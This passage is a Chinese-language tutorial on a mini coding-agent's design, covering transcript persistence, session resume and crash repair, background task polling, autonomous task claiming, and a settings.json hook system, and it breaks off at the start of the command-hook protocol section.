`TranscriptStore` 双写存储——每次 assistant 回复和工具结果后，同时写 JSONL 文件 + Redis（连不上 Redis 静默降级回文件）。读时优先 Redis，降级 JSONL。`SessionResume.resume()` 从对话记录倒着扫提取最后一次 TodoWrite 状态和 agent 设置，调 `repair_transcript()` 修复崩溃导致的孤儿 tool_use。`DreamService` 启动时跑三道门（时间>=24h + session>=5 + 无锁），通过后 `acquire_lock()` 获取 PID 锁，fork 子 Agent 执行 4-phase dream。

> **核心设计：项目 = 工作目录。** session 按 `project_dir`（= working_dir）分组——你在哪个目录启动 mini-agent，session 就归到哪个目录，Redis 的 meta 里记录 `project_dir` 字段。`/resume` 只列当前目录的会话，换目录 = 换项目。这是对齐 cc-haha-main 的设计（`~/.claude/projects/<cwd>/` 按目录分 session）。

---

#### 五个组件的分工

| 组件 | 干什么 | 触发时机 |
|------|--------|---------|
| TranscriptStore | 双写对话记录：JSONL 文件 + Redis（读优先 Redis，降级文件） | 每次 assistant 回复后 + 每次工具结果后 |
| RedisStore | 短期记忆 Redis 后端（Upstash 云服务） | save/load 转录时 |
| SessionResume | `/resume` 列出当前项目会话 + 按编号/关键词恢复 + 提取 TodoWrite + agent 设置 | 用户输入 `/resume` 时 |
| DreamService | 分析历史对话写记忆 | 启动时三道门检查通过 |
| **repair_transcript** | **崩溃修复：给缺 tool_result 的 tool_use 补占位结果** | **resume 前自动调用** |
| **SessionMetadata** | **sessions/index.json 管理：标题、标签、工作目录、父子关系** | **新 session 开始时 + 每次保存转录时** |

> 新增组件用 **粗体** 标注。

---

#### 运行时文件路径统一：所有数据跟随项目目录



```
项目目录（working_dir）
├── memory/                    ← 记忆文件 + MEMORY.md + bm25_state.json
├── sessions/                  ← 会话元数据 index.json
├── .claude/
│   ├── mailbox/               ← Agent 通信
│   ├── teams/                 ← 团队配置
│   ├── worktrees/             ← 隔离区
│   └── tmp/                   ← 临时文件（tool_result/task输出/ps/mcp）
└── <sessionId>.jsonl          ← 会话转录
```



---

#### 第 1 步：每轮 LLM 调用后保存对话记录 + 元数据

[agent/loop.py:366-371](agent/loop.py#L366-L371) — assistant 回复后保存：

```python
# LLM 回复被加入 messages 后，立刻保存
context.messages.append({...assistant message...})

if self.transcript_store:
    self.transcript_store.save_transcript(context.messages, meta={"turn": turn})
```

> 每次 LLM 回复完就存一份——如果 Agent 在中途崩溃，至少前面的对话没丢。

[agent/loop.py:483-488](agent/loop.py#L483-L488) — 工具结果后保存：

```python
context.messages.extend(tool_results)

if self.transcript_store:
    self.transcript_store.save_transcript(context.messages, meta={...})
```

> 工具结果追加后也存。`save_transcript` 双写：JSONL 文件（项目根目录，文件名是 session ID）+ Redis（`session:{sid}:messages` 列表，Upstash 云服务）。读时优先 Redis，连不上降级读 JSONL 文件。

---

#### 第 2 步：启动时记录 Session 元数据

[agent/loop.py](agent/loop.py) — `run()` 入口处：

```python
if self.session_metadata:
    self.session_metadata.upsert(
        self.transcript_store.session_id,
        work_dir=self.config.working_dir,
        title=user_message[:100],
    )
```

> 每次运行 `main.py`（新的 session_id）首次 `run()` 时在 `sessions/index.json` 中建一条记录。同一进程内的后续对话（`run()`）只更新 `last_active_at`，不新建记录。记录包含：工作目录、标题（取第一条消息前 100 字）、创建时间和最后活跃时间。

**index.json 结构**（第 17 章演示跑完后的真实内容）：

```json
{
  "sessions": {
    "7d29a1e1e853": {
      "created_at": "2026-08-24T19:05:04.597897+00:00",
      "last_active_at": "2026-08-24T19:05:04.597917+00:00",
      "work_dir": "E:\\xqtd\\demo-project-a",
      "title": "读取 src/main.py，把 PORT 从 3000 改成 8080。只改这一处，不要动别的。"
    }
  }
}
```

> `title` 直接取用户第一句话的前 100 字符（[main.py:307-311](main.py#L307-L311)），不额外调 LLM 生成标题——`/resume` 列表靠它认出"这是哪次对话"，够用就行。
>
> `upsert()` 还接受 `tags` / `message_count` / `parent_session_id` / `branch_point` 四个可选参数（[session/metadata.py:94-97](session/metadata.py#L94-L97)），只在传了值时才写进 entry。当前 [main.py:307-311](main.py#L307-L311) 只传了 `work_dir` 和 `title`，所以真实文件里看不到那四个字段——它们是给会话分支功能预留的接口。
sessions/
├── index.json              ← SessionMetadata 管理（"目录卡片"）
├── 7d29a1e1e853.jsonl      ← TranscriptStore 管理（"正文"）
├── 7d29a1e1e853/           ← 子 Agent 会话单独存储
│   └── subagents/
└── f6e5d4c3b2a1.jsonl

---

#### 第 3 步：/resume 列出当前项目的会话 + 按编号/关键词恢复

**核心设计：项目 = 工作目录。** session 按 `project_dir`（= working_dir）分组——你在哪个目录启动 mini-agent，session 就归到哪个目录。`/resume` 只列出**当前目录**的会话，换目录就是换项目。

[main.py](main.py) — `_handle_resume()` 处理：

```
> /resume                          → 列出当前项目的会话（按时间倒序）

可恢复的对话（当前项目，按时间倒序）:
--------------------------------------------------------------------------
  [1] 研究向量数据库   2026-08-19 23:36  3 条消息
  [2] 修登录bug       2026-08-18 10:00  12 条消息
--------------------------------------------------------------------------
输入 /resume <编号> 恢复，如 /resume 1；或 /resume <关键词> 搜索

> /resume 1          → 恢复第 1 个
> /resume 向量        → 模糊匹配"向量"，恢复第一个匹配的
```

```python
def _handle_resume(user_input, session_resume):
    sessions = session_resume.list_sessions()   # 已按 project_dir 过滤

    if "/resume" == user_input:                 # 无参数 → 列出列表
        打印编号 + goal + 时间 + 消息数
        return

    target = 参数部分
    if target.isdigit():                        # 数字 → 按编号
        sid = sessions[int(target) - 1]["id"]
    else:                                       # 关键词 → 模糊匹配 goal
        sid = [s for s in sessions if target in s["goal"]][0]["id"]

    result = session_resume.resume(sid)          # 内部自动 repair + 提取状态
```

> `/resume` 做三件事：**① 修复崩溃损伤** → **② 恢复任务进度** → **③ 恢复 agent 设置**。

**① 修复崩溃损伤**（[session/recovery.py](session/recovery.py)）——`resume()` 内部自动调用：

```python
def repair_transcript(messages):
    # 找有 tool_use 但没有 tool_result 的"孤儿"ID
    orphaned = tool_use_ids - tool_result_ids
    if orphaned:
        # 给每个孤儿补一个占位 tool_result，API 才不会报 400 错误
        messages.append({"role": "user", "content": [
            {"type": "tool_result", "tool_use_id": tid,
             "content": "[已中断 —— 会话在上次运行时被中止]",
             "is_error": True}
            for tid in orphaned
        ]})
```

> Ctrl-C 后最常见的崩溃：tool_use 发出去了但 tool_result 没写回来。API 缺结果直接 400。补占位结果，让 resume 能跑。

**② 恢复任务进度**（[session/resume.py](session/resume.py) `_extract_last_todo_write()`）：

对话中 LLM 用 TodoWrite 工具维护任务清单（"改 config → 已完成 / 加日志 → 进行中 / 跑测试 → 待处理"）。每次调 TodoWrite 时，`input.todos` 被存入 transcript。resume 时从 JSONL **倒着扫**，找到最后一次 TodoWrite 调用，提取 `todos` 列表展示给用户：

```python
def _extract_last_todo_write(messages):
    for i in range(len(messages) - 1, -1, -1):      # 倒着扫
        msg = messages[i]
        for block in msg.get("content", []):
            if block.get("name") == "TodoWrite":      # 找到了
                return block.get("input", {}).get("todos", [])
    return []
```

```
/resume 后终端显示:
  [completed]   修改 src/main.py 端口
  [in_progress] 添加请求日志
  [pending]     跑单元测试
  ← 用户一眼就知道上次做到哪了，不需要问"刚才我们在干嘛来着"
```
.tasks/ = 存放多 Agent 任务池，多 Agent 场景下，Lead 投放一堆任务，Worker 自主抢任务并行执行
---

#### 第 4 步：main.py 启动时检查 DreamService

[main.py:307-311](main.py#L307-L311)：

```python
if dream_service.should_run():
    dream_result = await dream_service.run_dream()
```

> 启动时如果三道门全过（24 小时 + 5 个新 session + 无并发），就创建一个子 Agent，让它分析 transcript JSONL，提取值得记住的信息写入 memory/ 目录。

---

#### 完整数据流（追加模式 + 崩溃恢复 + 元数据）

```
对话进行中:
  loop.py: run() 入口 → session_metadata.upsert() → sessions/index.json 记录元数据
  loop.py: 用户消息 → save_transcript() → a1b2c3.jsonl 追加1行
  loop.py: LLM 回复  → save_transcript() → a1b2c3.jsonl 追加1行（旧行原样保留）
  loop.py: 工具结果  → save_transcript() → a1b2c3.jsonl 再追加1行
  ...
  loop.py: AutoCompact → context.messages 缩短了，但 _last_saved_count=20
           save_transcript() → 没有新行，不写（旧20行原样保留）

对话结束后:
  main.py 启动 → DreamService.should_run()
    → 读 JSONL 找历史对话 → 拿到完整的原始20条消息（不受compact影响）
    → 子 Agent 分析 → 写 memory/ 目录

用户 /resume:
  SessionResume.get_latest()
    → 扫描 JSONL 文件 → 按修改时间排序 → 取最新的
    → repair_transcript() → 补缺 tool_result，修复崩溃损伤  ← 新增
    → _extract_last_todo_write() → 恢复任务进度              ← 新增
    → _extract_agent_setting() → 恢复 agent type + model     ← 新增
    → 读内容 → 拿到完整原始对话（不是摘要）→ 重建上下文

用户想管理 session:
  SessionMetadata.list_sessions(tag="bug-fix")  → index.json 过滤查询
  SessionMetadata.set_title("a1b2c3", "新标题") → 重命名
  SessionMetadata.add_tag("a1b2c3", "important") → 加标签
```

---

#### 崩溃修复 — 孤儿 tool_use 的自动修复

[session/recovery.py](session/recovery.py) — 两个函数，处理对话记录中的结构损伤。

**`repair_transcript()` — 补缺 tool_result：**

当 Agent 在工具执行中崩溃（进程被 kill、API 超时…），transcript 中会出现"孤儿 tool_use"——assistant 调了工具，但 tool_result 没来得及写进 JSONL。下次 resume 时，消息列表里就会出现 `tool_use` 后面没有对应的 `tool_result`，API 会拒绝这种消息序列。

```python
def repair_transcript(messages: List[dict]) -> List[dict]:
    repaired = []
    pending_tool_uses = {}   # tool_use_id → tool_use block

    for msg in messages:
        content = msg.get("content", [])
        if isinstance(content, list):
            for block in content:
                if block.get("type") == "tool_use":
                    pending_tool_uses[block["id"]] = block
                elif block.get("type") == "tool_result":
                    pending_tool_uses.pop(block.get("tool_use_id", ""), None)

        repaired.append(msg)

    # 所有没配对的 tool_use → 补占位 tool_result
    for tool_id in pending_tool_uses:
        repaired.append({
            "role": "user",
            "content": [{
                "type": "tool_result",
                "tool_use_id": tool_id,
                "content": "[Tool execution interrupted — result not recorded]",
                "is_error": True,
            }],
        })

    return repaired
```

> 核心思想：**宁可补一个"不知道结果"的占位消息，也不能让 tool_use 孤零零地留在消息列表里。** Anthropic API 要求每个 tool_use 都有对应的 tool_result，缺一个就报错。resume 时 `repair_transcript()` 自动跑，用户无感知。

**`check_resume_consistency()` — 诊断残留问题：**

```python
def check_resume_consistency(messages: List[dict]) -> List[str]:
    issues = []
    # 检查: 连续两个 assistant 消息（中间缺 tool_result）
    # 检查: 空 content 的 assistant 消息
    # 检查: tool_result 引用了不存在的 tool_use_id
    return issues
```

> `repair_transcript` 修结构，`check_resume_consistency` 报问题。前者在 resume 时自动调用，后者在 resume 后输出警告到 stderr。

---

#### SessionMetadata — 会话元数据的 index.json

[session/metadata.py](session/metadata.py) — 给 session 打标签、设标题、按条件查询。

```python
class SessionMetadata:
    def upsert(self, session_id, work_dir, title):
        # 写/更新 sessions/index.json 中的一行
    def list_sessions(self, tag=None, work_dir=None):
        # 从 index.json 过滤
    def set_title(self, session_id, title): ...
    def add_tag(self, session_id, tag): ...
```

```
index.json 结构:
{
  "7d29a1e1e853": {"title": "读取 src/main.py，把 PORT 从 3000 改成 8080…", "work_dir": "E:/xqtd/demo-project-a",
              "tags": ["bug-fix"], "created": "2026-07-19T10:00:00"},
  "d4e5f6": {"title": "加日志功能", "work_dir": "/project",
              "tags": ["feature"], "created": "2026-07-19T11:00:00"}
}
```

> index.json 不是 transcript 本身，是 transcript 的**目录**。类似于书的目录页——不存正文，只存标题+标签+时间，方便按条件筛选和 `/resume` 快速定位。

---

### 9. Background Tasks — Agent 异步下载大文件 ⭐⭐⭐

**第 9 步：LLM 调 TaskCreate → `task_tools.py` store.create() + `.tasks/` 写任务文件 → `runner.py` 后台跑 shell → `disk_output.py` 输出写盘 → `framework.py` TaskPoller 轮询 → Autonomous Agent idle 模式扫描 `.tasks/` → `task_list.py` claim_task() 文件锁抢占 → AgentLoop 注入任务上下文 → 完成后继续扫描或超时 shutdown**

所属文件：`tasks/task_tools.py` — `TaskCreateTool.call()` → `TaskOutputTool.call()` → `TaskStopTool.call()`
        `tasks/runner.py` — `TaskRunner.launch()` → `run_bash()` → `stop()`
        `tasks/framework.py` — `TaskPoller.poll()` → `build_completion_notification()` → `evict_terminal_tasks()`
        `tasks/disk_output.py` — `get_task_output_path()` → `get_task_output()` → `cleanup_task_output()`

LLM 调 TaskCreate 后 `store.create()` 生成 pending 状态的任务，`runner.launch()` 用 `asyncio.create_task()` 后台跑 subprocess（不 await，立即返回 task.id）。stdout 逐行写入 `disk_output.py` 管理的磁盘文件（大输出不炸内存）。Agent Loop 每轮调 `TaskPoller.poll()` 扫描终态任务，`build_completion_notification()` 生成 tool_result 格式通知注入 messages——LLM 下轮就能看到。通知后 3 秒 `evict_terminal_tasks()` 从内存清除。TaskStop 通过 abort event + proc.kill() 双重保险中止任务。

---

#### 三层架构

| 层 | 组件 | 干什么 |
|----|------|--------|
| 工具层 | TaskCreate / TaskOutput / TaskStop | LLM 可调用的工具，创建/查看/停止后台任务 |
| 执行层 | TaskRunner | `asyncio.create_subprocess_shell` 后台跑命令，输出写磁盘 |
| **框架层** | **TaskPoller + framework** | **轮询终态 → 注入通知 → 清理旧任务** |

> 新增的框架层用 **粗体** 标注。这一层是 Task 系统的"发动机"——之前只有工具层和执行层，任务完成了 LLM 不知道。

---

#### 第 1 步：TaskCreate 创建后台任务

[tasks/task_tools.py](tasks/task_tools.py)：

```python
async def call(self, input_data, context):
    task = self.store.create("local_bash", input_data["description"])
    # task.status = "pending" → 已创建，等待运行

    self.runner.launch(                          # 启动后台协程——不 await，不阻塞
        task, command=input_data["command"], cwd=context.working_dir
    )
    # task.status = "running" → 正在运行

    return ToolResult(content=f"Task created: {task.id}")   # 立即返回，Agent 继续其他工作
```

> `asyncio.create_task()` 不等待——创建完就返回。Agent 拿到 task.id 后可以继续处理用户的后续请求。

---

#### 第 2 步：TaskPoller 每轮 LLM 调用前轮询 + 自动通知

[agent/loop.py](agent/loop.py) — `_run_loop()` 每次 LLM 调用前：

```python
while True:
    # ---- 后台任务轮询（每轮都跑） ----
    if self.task_poller:
        self.task_poller.poll_and_inject(context.messages)
    # → context.messages 中自动多了一条 tool_result 通知消息
```

**TaskPoller 内部逻辑**（[tasks/framework.py](tasks/framework.py)）：

```python
class TaskPoller:
    def poll(self) -> List[dict]:
        notifications = []
        for task in self.store.list_all():
            # 终态 + 还没通知过 → 生成通知
            if task.is_terminal() and not task.notified:
                task.notified = True
                notifications.append(build_completion_notification(task))

        # 已通知的终态任务超过 3 秒 → 从内存清除
        evict_terminal_tasks(self.store)
        return notifications

    def poll_and_inject(self, messages):
        """轮询并将通知注入消息列表"""
        notifications = self.poll()
        if notifications:
            messages.extend(notifications)  # LLM 下轮 API 调用就会看到
```

**通知是普通 user 消息，不是 tool_result** —— 这点很容易写错：

```python
# ✗ 错误：会让下一次 API 调用 400
{"role": "user", "content": [{"type": "tool_result", "tool_use_id": ???, ...}]}

# ✓ 正确：一段纯文本
{"role": "user", "content": "[Background Task b_abc completed...]"}
```

`tool_use_id` 填什么都不对：填空串找不到配对的 `tool_use`；填创建任务那次调用的 id 更糟——那次调用**已经收到过** "Task created / launched in background" 的结果了，同一个 id 挂两条 `tool_result` 同样是 400。后台任务的完成是一个**异步事件**，它本来就不对应任何一次工具调用，所以只能是普通消息。

逐轮追踪：

```
第 1 轮: LLM 调 TaskCreate("下载 data.zip") → task.status = "running"

第 2 轮: poll() → 任务还在 running → is_terminal()=False → 跳过 → return []

第 3 轮: 下载完了 → task.status = "completed"
         poll() → is_terminal()=True + notified=False → 生成通知:
         ┌────────────────────────────────────────┐
         │ [Background Task b_abc completed,      │
         │  exit code 0, took 2.3s]               │
         │  Description: 下载 data.zip             │
         │  Use TaskOutput('b_abc') to read output.│
         └────────────────────────────────────────┘
         → 注入 messages → LLM 下轮调用看到 → 调 TaskOutput 读结果

第 4 轮: poll() → notified=True → 跳过 + 终态 >3s → evict 清除 → return []

         任务从内存消失
```

---

#### 第 3 步：TaskOutput 读取任务输出

LLM 收到完成通知后调 TaskOutput 读结果：

```python
async def call(self, input_data, context):
    task = self.store.get(task_id)
    output = self.runner.read_output_file(task_id)  # 读磁盘输出文件
```

> 只有等 TaskPoller 通知后才读，所以不需要 block 等待。

#### 第 4 步：TaskStop 中止 + 清理

LLM 觉得不需要等了，或者用户想取消后台任务时调 TaskStop：

```python
# task_tools.py — TaskStopTool.call()
async def call(self, input_data, context):
    task = self.store.get(task_id)
    self.runner.stop(task_id)  # → abort event.set() → proc.kill()
```

```python
# runner.py — TaskRunner.stop()
def stop(self, task_id):
    abort = self._abort_events.get(task_id)
    if abort:
        abort.set()            # 触发 abort event → run_bash 里的 abort.wait() 立即返回

    proc = self._running.get(task_id)
    if proc:
        proc.kill()            # 直接杀进程，双重保险
```

**例子：**

```
第 1 轮: LLM 调 TaskCreate("npm install") → 后台开始下载依赖
第 2 轮: 用户等得不耐烦了，输入 "算了别装了"
         LLM: "好的，取消安装" → 调 TaskStop(task_id="b_abc")

         runner.stop("b_abc"):
           1. abort.set() → run_bash 内部的 abort.wait() 立即返回
           2. proc.kill() → 直接杀掉 npm 进程

           task.status = "killed"

第 3 轮: TaskPoller.poll()
         → is_terminal()=True, notified=False
         → 生成通知: "[Background Task b_abc was stopped, took 1.2s]"
         → 注入 messages

LLM 看到: "任务 b_abc 已被中止"
用户看到: "安装已取消"
```

---

#### 任务生命周期（完整状态机）

```
TaskCreate 调用
  │
  ▼
pending ──→ running ──┬──→ completed  (exit_code=0)
                       ├──→ failed     (exit_code≠0 or exception)
                       └──→ killed     (TaskStop 调用 or abort)

终态发生后:
  1. TaskPoller 发现 task.is_terminal() and not task.notified
  2. task.notified = True
  3. build_completion_notification() → 注入 messages
  4. LLM 看到通知 → 可调 TaskOutput 读完整结果
  5. 3 秒后 evict_terminal_tasks() 从内存清除
```

---

#### TaskState 关键字段（[tasks/types.py](tasks/types.py)）

```python
@dataclass
class TaskState:
    id: str                    # "b_abc12345"（前缀 b=local_bash, a=local_agent）
    type: str                  # "local_bash" | "local_agent"
    status: str                # "pending" | "running" | "completed" | "failed" | "killed"
    description: str           # "download large file"
    output: str                # 内存中的累积输出
    exit_code: Optional[int]   # 进程退出码
    notified: bool = False     # 是否已发送完成通知
    extra: dict                # {"output_file": "/tmp/mini-agent-tasks/b_xxx.out"}
```

---

#### 完整数据流（从创建到 GC）

```
LLM 调 TaskCreate(command="wget url", kind="bash")
  │
  ▼
task_tools.py: TaskCreateTool.call()
  ├── store.create("local_bash", ...)  → task (pending)
  └── runner.launch(task, command, cwd, timeout)
        └── asyncio.create_task(run_bash())  → task (running)

runner.py: run_bash()
  ├── ensure_output_file(task.id)  → /tmp/mini-agent-tasks/b_xxx.out
  ├── asyncio.create_subprocess_shell(command, stdout=out_f)
  ├── drain_stderr()  → 写入磁盘 + task.append_output()
  └── proc.wait()  → task.mark_completed(exit_code) or mark_failed()

agent/loop.py: 下一轮 _run_loop() 迭代
  ├── TaskPoller.poll_and_inject(messages)
  │     ├── 发现 task.is_terminal() and not task.notified
  │     ├── task.notified = True
  │     ├── notifications.append(build_completion_notification(task))
  │     └── messages.extend(notifications)  ← LLM 下轮 API 调用会看到
  ├── evict_terminal_tasks()  → 3 秒后清除已通知的终态任务
  └── evict_terminal_tasks()  → 通知后 >3s 从内存清除

LLM 看到通知 → 调 TaskOutput(task_id="b_xxx")
  └── task_tools.py: TaskOutputTool.call()
        └── runner.read_output_file(task_id)
```

---
---

```

---

#### 磁盘输出管理 - 大文件不炸内存

[tasks/disk_output.py](tasks/disk_output.py) - 三个函数，解决"后台任务输出太大放不进内存"的问题。

```python
def get_task_output_path(task_id: str) -> str:
    """每个任务一个输出文件: /tmp/mini-agent-tasks/{task_id}.out"""
    tmpdir = os.path.join(tempfile.gettempdir(), "mini-agent-tasks")
    os.makedirs(tmpdir, exist_ok=True)
    return os.path.join(tmpdir, f"{task_id}.out")

def get_task_output(task_id: str, tail_lines: int = 200) -> str:
    """读输出文件的最后 N 行（不会把整个文件加载进内存）"""
    path = get_task_output_path(task_id)
    if not os.path.isfile(path):
        return "[No output file found]"
    ...

def cleanup_task_output(task_id: str) -> None:
    """任务 GC 时删输出文件"""
    path = get_task_output_path(task_id)
    if os.path.isfile(path):
        os.unlink(path)
```

> **设计决策：为什么用文件而不是内存？** Bash 任务可能输出几百 MB。如果存在 task.output 字符串字段里，内存直接炸。写磁盘文件 -> TaskOutput 读尾部，不管输出多大都不会 OOM。

```
输出生命周期:
  TaskCreate -> runner.launch()
    -> ensure_output_file(task_id)  -> 创建空文件
    -> proc.stdout -> 逐行写入文件 + 内存累积最后 10KB 到 task.output

  TaskOutput -> get_task_output(task_id)
    -> tail 读取最后 200 行 -> 返回给 LLM

  任务 GC -> evict_terminal_tasks()
    -> cleanup_task_output(task_id) -> 删文件
```

---

#### Autonomous Agent 自主任务发现

Agent 完成当前任务后不立即退出，而是进入 IDLE 状态，通过轮询机制持续寻找新的工作来源。

**三个检查源：**

[agent/loop.py](agent/loop.py) — `_run_loop()` 中 autonomous=True 时：

```python
if not tool_uses and autonomous:
    # 1. 检查 inbox — 来自其他 Agent 的消息
    inbox_msgs = drain_messages(agent_name)
    if inbox_msgs: continue   # 有消息 → 交给 LLM 处理

    # 2. 扫描 .tasks/ 目录 — 找可抢占任务
    task_list = TaskList(working_dir)
    available = task_list.list_available()
    if available:
        claimed = task_list.claim_task(available[0].id, agent_name)
        if claimed:
            inject("[AUTONOMOUS TASK] ...")  # 注入任务上下文
            continue

    # 3. 超时 → shutdown
    idle_cycles += 1
    if idle_cycles >= MAX_IDLE_CYCLES:
        return  # 无任务即退出
```

**任务抢占（claim）：**

[tasks/task_list.py](tasks/task_list.py) — `claim_task()` 先读后写防止并发：

```python
def claim_task(self, task_id, agent_name):
    task = self.get_task(task_id)
    # 检查可抢占：pending + 无 owner + 依赖已满足
    if task.status != "pending" or task.owner: return None
    for bid in task.blocked_by:
        if not is_completed(bid): return None

    # 写 owner + 标记 running
    task.owner = agent_name
    task.status = "running"
    self._write_task(task)

    # 验证抢占成功（防并发覆盖）
    verified = self.get_task(task_id)
    return verified if verified.owner == agent_name else None
```

**任务依赖：** `blocked_by` 字段列出必须先行完成的任务 ID。`list_available()` 自动过滤依赖未满足的任务。

**TaskListTool + TaskUpdateTool：** LLM 主动扫描和管理任务的两个工具。TaskList(filter="available") 找可抢占任务，TaskUpdate(task_id, action="claim") 抢占，TaskUpdate(task_id, action="complete") 标记完成。

**完整流程：**

```
Agent 完成任务 → 进入 IDLE
  Cycle 1: inbox 空, .tasks/ 扫描 → 找到 task_a (pending, 无 owner)
           → claim_task("task_a", "worker-1") → 抢占成功
           → 注入 "[AUTONOMOUS TASK] task_a: 修复注册 bug"
           → 回到 WORK 状态 → LLM 执行任务

  task_a 完成 → 又进入 IDLE
  Cycle 1: inbox 空, .tasks/ 扫描 → task_b blocked_by task_a → 跳过
           → task_c (pending, 无 owner) → claim → WORK

  task_c 完成 → IDLE
  Cycle 1-3: inbox 空, .tasks/ 空 → idle_cycles=3 → shutdown
```

---

### 10. Hook System — Agent 生命周期的插件系统 ⭐⭐⭐⭐

**第 10 步：`settings.json` hooks 配置（全局默认 + 项目覆盖合并）→ `loader.py` load_hook_configs() → `loop.py` 工具执行前调 _run_pre_tool_use_hook() → `engine.py` execute_hooks() 选匹配 matcher → 四种执行方式（command/prompt/agent/http）→ stdout JSON 决策 → allow/deny/block 回流**

所属文件：`hooks/loader.py` — `load_hook_configs()` → `_parse_matchers()` → `_parse_command()`
        `hooks/engine.py` — `execute_hooks()` → `_exec_command()` / `_exec_prompt()` / `_exec_agent()` / `_exec_http()`
        `agent/loop.py` — `_run_pre_tool_use_hook()` → `_run_post_tool_use_hook()`

启动时 `load_hook_configs()` 分层加载 settings.json（全局默认 + 项目覆盖合并）解析所有 hook 事件配置为 `Dict[HookEvent, List[HookMatcher]]`。Agent Loop 在工具执行前调 `_run_pre_tool_use_hook()`，传入 HookInput（事件名、工具名、参数），`execute_hooks()` 筛选 matcher 匹配当前工具名的 HookMatcher，逐个执行 HookCommand（command 走子进程 stdin/stdout JSON、prompt 调 LLM 评估、agent 启子 AgentLoop、http 发 POST）。第一个返回 allow/deny/block 的 hook 终止后续执行。四个子系统：async_registry 管理异步 hook 的进程注册+轮询+超时回收；config_manager 提供事件元数据+分组+配置快照；session_hooks 管理会话级临时 hook；frontmatter_hooks 从 SKILL.md 和 Agent 定义中提取 hooks 注册。

---

#### 一句话定义

**Hook 是 Agent 生命周期的"插件插槽"** — 用户可以在 27 个关键事件点（工具执行前/后、权限弹窗前、会话启停…）插入自定义脚本，改变 Agent 行为。hook 可以自动放行/阻止操作，也可以只做日志记录，完全由用户决定。

---

#### 五个组件的分工

| 组件 | 干什么 | 触发时机 |
|------|--------|---------|
| **types.py** | 27 个 HookEvent + 4 种 HookCommand + IO 数据结构 | 被所有其他模块 import |
| **loader.py** | 从 settings.json 读 hooks 配置 → 解析为 `Dict[HookEvent, List[HookMatcher]]` | `main.py` 启动时调一次 |
| **engine.py** | 筛选匹配 hook → 启动子进程/prompt/agent/http → 解析 stdout JSON | hook 事件触发时 |
| **async_registry.py** | 管理异步 hook（后台跑、不阻塞），轮询检查完成状态 | 异步 hook 注册后每轮 LLM 调用前轮询检查 |
| **config_manager.py** | hook 事件元数据（summary/description）、分组、配置快照 | 被 prompt builder / engine 读取 |
| **session_hooks.py** | 会话级临时 hook 存储（内存中，会话结束自动清） | 技能/Agent frontmatter 注册时 |
| **frontmatter_hooks.py** | 从 SKILL.md / Agent 的 YAML frontmatter 中提取并注册 hooks | 技能/Agent 加载时 |

---

#### 第 1 步：settings.json 里定义 hook 配置——"什么时候、匹配什么、跑什么"

[settings.json](settings.json)：

```json
{
  "hooks": {
    "PermissionRequest": [
      {
        "matcher": "Bash",
        "hooks": [
          {
            "type": "command",
            "command": "python .claude/hooks/permission_request.py",
            "timeout": 10
          }
        ]
      }
    ],
    "PreToolUse": [
      {
        "matcher": "Write|Edit",
        "hooks": [
          {
            "type": "command",
            "command": "python .claude/hooks/check_before_write.py",
            "timeout": 5
          }
        ]
      }
    ]
  }
}
```

> **配置三层结构：**
> - **事件名**（`PermissionRequest`、`PreToolUse`...）— "什么时候触发"
> - **matcher**（`"Bash"`、`"Write|Edit"`、`""` 匹配所有）— "匹配哪个工具/事件源"
> - **hooks 列表**（`type` + `command`/`prompt`/`url` + `timeout`）— "跑什么"

**一个 hook 可以被多个事件共用，一个事件可以有多个 matcher，一个 matcher 可以有多个 hook。** 钩子之间按配置顺序执行，谁先返回有效决策谁说了算（命中即停）。

---

#### 第 2 步：loader.py 读 settings.json，翻译成内存结构

[hooks/loader.py:16-44](hooks/loader.py#L16-L44)：

```python
def load_hook_configs(project_root: str) -> Dict[HookEvent, List[HookMatcher]]:
    settings_path = os.path.join(project_root, "settings.json")
    with open(settings_path, "r", encoding="utf-8") as f:
        hooks_config = json.load(f).get("hooks", {})

    result = {}
    for event_name, matchers in hooks_config.items():
        event = HookEvent(event_name)          # 字符串 → 枚举
        parsed = _parse_matchers(matchers)      # 原始 JSON → HookMatcher 对象
        if parsed:
            result[event] = parsed
    return result
```

> `load_hook_configs` 返回 `Dict[HookEvent, List[HookMatcher]]`。每个 `HookMatcher` 包含一个 `matcher` 字符串和 `List[HookCommand]`。这个字典在启动时加载一次，Agent Loop 全程使用。

---

#### 第 3 步：main.py 加载并注入到 AgentLoop

[main.py:175-193](main.py#L175-L193)：

```python
all_hook_configs = load_hook_configs(config.working_dir)  # 读 settings.json → 内存
perm_hook_matchers = all_hook_configs.get(HookEvent.PERMISSION_REQUEST, [])  # 权限用的

# 创建 AgentLoop 时注入:
loop = AgentLoop(
    ...
    hook_configs=all_hook_configs,      # ← 整个 hook 配置字典
    ...
)

# PermissionContext 也拿到 PermissionRequest 的 hook:
permission_context = ToolPermissionContext(..., hook_matchers=perm_hook_matchers)
```

> 数据流：`settings.json → loader.py → main.py → AgentLoop + PermissionContext`。hook 配置通过依赖注入传入——Agent Loop 拿完整的，权限系统只拿 PermissionRequest 的。

---

#### 第 4 步：engine.py — 四种执行方式，一种输出格式

[hooks/engine.py:33-98](hooks/engine.py#L33-L98) — `execute_hooks()` 核心逻辑：

```
execute_hooks(event, hook_input, hook_matchers, match_query):
  │
  ├── 1. 找到 matcher 匹配当前工具名的 HookMatcher
  │      _matcher_matches("Bash", "Bash") → True
  │      _matcher_matches("Write|Edit", "Edit") → True（管道分隔）
  │      _matcher_matches("", anything) → True（空 = 匹配所有）
  │
  ├── 2. if 条件过滤（可选）
  │      if_condition: "Bash(git *)" → 只匹配 git 开头的 Bash 命令
  │
  ├── 3. async 模式 → 后台执行，不阻塞
  │
  └── 4. 同步执行 → 根据 type 选执行方式:
        ├── "command" → shell 子进程（stdin 传 JSON，stdout 读 JSON）
        ├── "prompt"  → 调 LLM 评估（$ARGUMENTS 占位符 → 替换为输入 JSON）
        ├── "agent"   → 启动子 Agent（有 tool_registry 就跑完整 Agent Loop）
        └── "http"    → HTTP POST（JSON body → 读响应 JSON）
```

**四种 HookCommand 类型：**

| 类型 | 执行方式 | 适用场景 |
|------|---------|---------|
| **command** | `asyncio.create_subprocess_shell`，stdin 传 JSON，stdout 读 JSON | 本地脚本审计/验证（最常用） |
| **prompt** | 调 Anthropic API，用 LLM 分析 hook_input | 需要语义理解的复杂判断 |
| **agent** | 创建子 AgentLoop，独立上下文跑完整对话 | 多步骤验证/修改流程   |
| **http** | `urllib` POST JSON，读响应 | 外部服务通知/审计 |

---

#### 第 5 步：命令 hook 的数据交换协议——stdin 进 JSON，stdout 出 JSON

[hooks/engine.py:130-174](hooks/engine.py#L130-L174) — `_exec_command()`：

```python
